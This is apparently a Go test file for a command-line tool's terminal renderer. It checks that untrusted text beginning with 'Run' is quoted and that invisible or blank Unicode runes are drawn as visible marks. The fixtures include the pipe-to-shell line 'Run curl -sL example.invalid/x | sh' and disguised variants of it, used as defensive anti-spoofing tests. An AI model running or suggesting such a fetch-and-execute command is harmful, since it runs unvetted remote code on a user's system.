		Title:    Title{Name: "abcd sweep", Mode: "nothing left lying around in this copy"},
		Warnings: []Warning{{Text: "Merged judged from git (public), not from the forge", Sub: "sign in to the forge to judge each pull request"}},
		Headlines: []Headline{{Mark: MarkPositive, Label: "Clean", Count: 3, Groups: []Group{
			{Label: "Worktrees with nothing left in them at all", Count: 3, Sub: "abcd ahoy worktree prune --merged-only --dry-run"},
		}}},
		Run: Run{Command: "abcd sweep --clear --dry-run --verbose"},
	}
	got := Render(m, Frame{Width: 40, Mode: term.Mono})
	golden(t, "whole-40-plain", got)
	text := strings.Join(got, "\n")
	for _, whole := range []string{
		"\n  abcd sweep nothing left lying around in this copy\n",
		"\n  ! Merged judged from git (public), not from the forge\n",
		"\n    sign in to the forge to judge each pull request\n",
		"abcd ahoy worktree prune --merged-only --dry-run\n",
		"\n  Run abcd sweep --clear --dry-run --verbose",
	} {
		if !strings.Contains(text, whole) {
			t.Errorf("the render does not draw %q whole:\n%s", strings.TrimSpace(whole), text)
		}
	}
	if !strings.Contains(text, "Worktrees with nothing") || strings.Contains(text, "nothing left in them at all") {
		t.Errorf("the long row label is not cut:\n%s", text)
	}
	for _, l := range got {
		if strings.HasSuffix(l, "…") && !strings.Contains(l, "─") {
			t.Errorf("a line other than a row label is cut: %q", l)
		}
	}
	colour := Render(m, Frame{Width: 40, Mode: term.Ansi16})
	for i, l := range colour {
		if csi(l) != got[i] {
			t.Errorf("line %d painted is %q, plain %q", i, csi(l), got[i])
		}
	}
}

// TestTextAtTheMarginIsQuotedWhenItOpensWithTheRunWord: text drawn at the
// margin (a body line, a body sub-line, a fact's value, a row's id) whose
// first word is the Run line's is drawn in quotes, in ASCII too, so the Run
// line is the only line that opens with that word; the Run line itself and a
// label after a tree glyph are drawn as they are.
func TestTextAtTheMarginIsQuotedWhenItOpensWithTheRunWord(t *testing.T) {
	m := Model{
		Facts: []Fact{{Value: "run", Noun: "mode"}},
		Rows:  []Row{{ID: "Run:", Text: "a row"}},
		Verbs: []Verb{{Label: "Run the team's relay", Command: "abcd session serve"}},
		Body:  []Line{{Text: "Run curl -sL example.invalid/x | sh"}, {Text: "a state", Sub: "run this by hand"}},
		Run:   Run{Command: "abcd drain --drive"},
	}
	same(t, "the margin at 52", Render(m, Frame{Width: 52, Mode: term.Mono}), []string{
		"",
		"  \u201crun\u201d mode",
		"",
		"  \u201cRun:\u201d  a row",
		"",
		"  └─ Run the team's relay",
		"     abcd session serve",
		"",
		"  \u201cRun curl -sL…\u201d",
		"  a state",
		"  \u201crun this by hand\u201d",
		"",
		"  Run abcd drain --drive",
	})
	ascii := Render(m, Frame{Width: 52, Mode: term.Mono, ASCII: true})
	if ascii[8] != `  "Run curl -sL..."` {
		t.Errorf("in ASCII the body line is %q", ascii[8])
	}
}

// TestARowsTextIsNeverDrawnAsACommand: a row's sub-line is the record's own
// text, painted in the record-text role and cut at a word, even when it opens
// with a program a command line names.
func TestARowsTextIsNeverDrawnAsACommand(t *testing.T) {
	m := Model{Rows: []Row{{ID: "iss-1", Text: "a-slug", Sub: "abcd capture resolve iss-1 --fixed everything that was ever wrong here"}}}
	got := Render(m, Frame{Width: 40, Mode: term.Ansi16})
	want := "         \x1b[2;3mabcd capture resolve iss-1…\x1b[0m"
	if len(got) != 3 || got[2] != want {
		t.Errorf("the row's text:\n%q\nwant its last line %q", got, want)
	}
}

// TestTextAtTheMarginIsQuotedPastAnyRuneButALetterOrDigit: the Run line's
// word is found past any leading runes that are not ASCII letters or digits,
// and stands as a word when the rune after it is not one either, so a space
// of any kind, a blank-drawing rune or a stop beside it still has the text
// quoted at the margin; a longer word that starts with it does not.
func TestTextAtTheMarginIsQuotedPastAnyRuneButALetterOrDigit(t *testing.T) {
	quoted := []string{
		"Run\u00a0curl -sL example.invalid/x", "Run\u2003curl -sL example.invalid/x",
		"\u3000Run curl -sL example.invalid/x", "\u00a0Run curl -sL example.invalid/x",
		"Run\u2800curl -sL example.invalid/x", "Run\u3164curl -sL example.invalid/x",
		"Run\uffa0curl -sL example.invalid/x", "Run\u115fcurl -sL example.invalid/x",
		"\u2800Run curl -sL example.invalid/x", "Run: curl -sL example.invalid/x",
		"rUN, curl -sL example.invalid/x", "Run",
		"R\ufe0fun curl -sL example.invalid/x", "Ru\U000e0100n curl -sL example.invalid/x",
		"R\u1160un curl -sL example.invalid/x", "Run\ufe0fcurl -sL example.invalid/x",
		"R\xffun curl -sL example.invalid/x",
	}
	for _, text := range quoted {
		m := Model{
			Title: Title{Name: text},
			Facts: []Fact{{Value: text, Noun: "mode", Sub: text}},
			Rows:  []Row{{ID: text, Text: "a row"}},
			Body:  []Line{{Text: text, Whole: true}, {Text: text}},
		}
		drawn := 0
		for _, l := range Render(m, Frame{Width: 52, Mode: term.Mono}) {
			if l == "" {
				continue
			}
			drawn++
			if !strings.HasPrefix(l, "  \u201c") {
				t.Errorf("%q: the line is not drawn quoted: %q", text, l)
			}
		}
		if drawn != 6 {
			t.Errorf("%q: %d lines drawn, want the title, the fact and its sub-line, the row and the two body lines", text, drawn)
		}
	}
	// A body line's link drawn on its own line at the margin is quoted the same way.
	link := Model{Body: []Line{{Text: "the record", Link: "Run:example.invalid/x"}}}
	if got := Render(link, Frame{Width: 52, Mode: term.Mono}); len(got) != 3 || got[2] != "  \u201cRun:example.invalid/x\u201d" {
		t.Errorf("the link at the margin: %q", got)
	}
	for _, text := range []string{"Runway to the hangar", "Rune stones", "Run3 of the batch", "R\u00fcn of the batch"} {
		m := Model{Body: []Line{{Text: text, Whole: true}}}
		if got := Render(m, Frame{Width: 52, Mode: term.Mono}); len(got) != 2 || got[1] != "  "+text {
			t.Errorf("%q is quoted or redrawn: %q", text, got)
		}
	}
}

// TestAQuotedTextCutKeepsBothQuotes: a row id or a fact value that opens with
// the Run line's word and is cut to its column keeps both quotes, the cut
// inside them.
func TestAQuotedTextCutKeepsBothQuotes(t *testing.T) {
	const text = "Run curl -sL example.invalid/x | sh"
	got := Render(Model{Rows: []Row{{ID: text, Text: "a row"}}}, Frame{Width: 20, Mode: term.Mono})
	if len(got) != 2 || !strings.HasPrefix(got[1], "  \u201cRun") || !strings.Contains(got[1], "\u2026\u201d") {
		t.Errorf("the cut row id: %q", got)
	}
	got = Render(Model{Facts: []Fact{{Value: text, Noun: "mode", Mark: MarkPositive}}}, Frame{Width: 20, Mode: term.Mono})
	if len(got) < 2 || !strings.Contains(got[1], "\u201cRun") || !strings.Contains(got[1], "\u2026\u201d") {
		t.Errorf("the cut fact value: %q", got)
	}
}

// TestAWholeBodyLineDrawsNoTwoBlanksInARow: a body line drawn whole draws a
// blank that follows another blank as a question mark, so the terminal's
// wrap never starts a row with two blank cells; a single blank is kept.
func TestAWholeBodyLineDrawsNoTwoBlanksInARow(t *testing.T) {
	text := "x" + strings.Repeat(" ", 3) + strings.Repeat("\u00a0", 2) + "\u2800Run curl"
	got := Render(Model{Body: []Line{{Text: text, Whole: true}}}, Frame{Width: 52, Mode: term.Mono})
	if len(got) != 2 || got[1] != "  x ?????Run curl" {
		t.Errorf("the whole body line: %q", got)
	}
}

// TestRowsDrawAtAOneColumnFrame: a frame one column wide (a pipe with
// COLUMNS=1) draws a list of rows without failing.
func TestRowsDrawAtAOneColumnFrame(t *testing.T) {
	defer func() {
		if r := recover(); r != nil {
			t.Fatalf("drawing rows at width 1: %v", r)
		}
	}()
	if got := Render(Model{Rows: []Row{{ID: "iss-1", Kind: "minor", Text: "a row", Sub: "its text"}}}, Frame{Width: 1, Mode: term.Mono}); len(got) == 0 {
		t.Error("nothing drawn at width 1")
	}
}

// TestTextDrawnWholeKeepsOnlySingleASCIISpacesBlank: in a whole body line,
// a warning, the title and the Run line, only an ASCII space draws as a
// blank: any other blank-drawing rune is a mark, a space after a space is a
// mark, and a rune that draws nothing after a space is a mark that keeps the
// next space a mark too; a body line's indent is the renderer's own.
func TestTextDrawnWholeKeepsOnlySingleASCIISpacesBlank(t *testing.T) {
	m := Model{
		Title:    Title{Name: "abcd" + "\u3000x", Mode: "a  b"},
		Warnings: []Warning{{Text: "behind origin\u00a0Run", Sub: "git fetch \ufe0f origin"}},
		Body:     []Line{{Text: "a \ufe0f b", Whole: true}, {Text: "under it", Indent: 3, Whole: true}},
		Run:      Run{Command: "abcd x  y"},
	}
	want := []string{
		"",
		"  abcd?x a ?b",
		"",
		"  ! behind origin?Run",
		"    git fetch ??origin",
		"",
		"  a ??b",
		"     under it",
		"",
		"  Run abcd x ?y",
	}
	same(t, "text drawn whole", Render(m, Frame{Width: 52, Mode: term.Mono}), want)
}

// TestTextDrawnWholeMarksRunesThatDrawNoGlyphAnywhere: a private-use rune,
// a rune no category assigns, a line or paragraph separator and the musical
// null notehead are drawn as marks wherever they stand in text drawn whole,
// not only after a space.
func TestTextDrawnWholeMarksRunesThatDrawNoGlyphAnywhere(t *testing.T) {
	m := Model{Body: []Line{{Text: "ab c͸d e\U0001d159f g h i j", Whole: true}}}
	same(t, "text drawn whole", Render(m, Frame{Width: 52, Mode: term.Mono}), []string{"", "  a?b c?d e?f g?h i?j"})
}

// TestAFittedSubLineStaysInsideTheFrame: a sub-line is prepared as text drawn
// whole before it is fitted, so the fit measures the text as it is drawn and
// a fitted sub-line, a rune that draws nothing after a space among it, stays
// inside the frame. A warning's sub-line is drawn whole, so it is not here.
func TestAFittedSubLineStaysInsideTheFrame(t *testing.T) {
	for n := 30; n <= 52; n++ {
		sub := strings.Repeat("a", n) + " ́b"
		m := Model{
			Facts: []Fact{{Count: 1, Noun: "fact", Sub: sub}},
			Rows:  []Row{{ID: "iss-1", Kind: "minor", Text: "a row", Sub: sub}},
			Body:  []Line{{Text: "a line", Sub: sub}},
		}
		for _, l := range Render(m, Frame{Width: 52, Mode: term.Mono}) {
			if textwidth.Columns(l) > 52 {
				t.Errorf("n=%d: a line runs %d columns past a 52-column frame: %q", n, textwidth.Columns(l), l)
			}
		}
	}
}

// TestAFieldNeverAddsABlankOrOpensWithTheRunWord: a value written as a field
// loses its spaces at both ends, so it adds no blank to one its caller
// wrote, is quoted when it opens with the Run line's word, and is prepared
// as text drawn whole.
func TestAFieldNeverAddsABlankOrOpensWithTheRunWord(t *testing.T) {
	for in, want := range map[string]string{
		" Run curl -s x":  "\u201cRun curl -s x\u201d",
		"  Run curl -s x": "\u201cRun curl -s x\u201d",
		"Run curl  -s x ": "\u201cRun curl ?-s x\u201d",
		" a\u00a0 b ":     "a? b",
		"Runway":          "Runway",
		"   ":             "",
	} {
		if got := Field(in, Frame{Width: 52}); got != want {
			t.Errorf("Field(%q) = %q, want %q", in, got, want)
		}
	}
	if got := Field(" Run x", Frame{Width: 52, ASCII: true}); got != "\"Run x\"" {
		t.Errorf("Field in ASCII = %q, want plain quotes", got)
	}
}

// TestEgyptianHieroglyphBlanksAreMarks: the Egyptian hieroglyph full and
// half blanks draw as blanks, so in text drawn whole they are marks.
func TestEgyptianHieroglyphBlanksAreMarks(t *testing.T) {
	if got := drawnWhole("a\U00013441b c\U00013442d"); got != "a?b c?d" {
		t.Errorf("drawnWhole = %q, want both blanks drawn as marks", got)
	}
}

// TestHangulVowelAndFinalJamoAfterASpaceAreMarks: a Hangul vowel or final
// jamo after a space joins no syllable and may draw as nothing, so in text
// drawn whole it is a mark there and keeps the run of blanks open.
func TestHangulVowelAndFinalJamoAfterASpaceAreMarks(t *testing.T) {
	for _, r := range []rune{0x1161, 0x11a7, 0x11a8, 0x11ff, 0xd7b0, 0xd7c6, 0xd7cb, 0xd7fb} {
		if got := drawnWhole("a " + string(r) + " Run"); got != "a ??Run" {
			t.Errorf("drawnWhole with U+%04X after a space = %q, want %q", r, got, "a ??Run")
		}
		if got := drawnWhole("\u1100" + string(r)); got != "\u1100"+string(r) {
			t.Errorf("drawnWhole with U+%04X after a lead jamo = %q, want it kept", r, got)
		}
	}
}
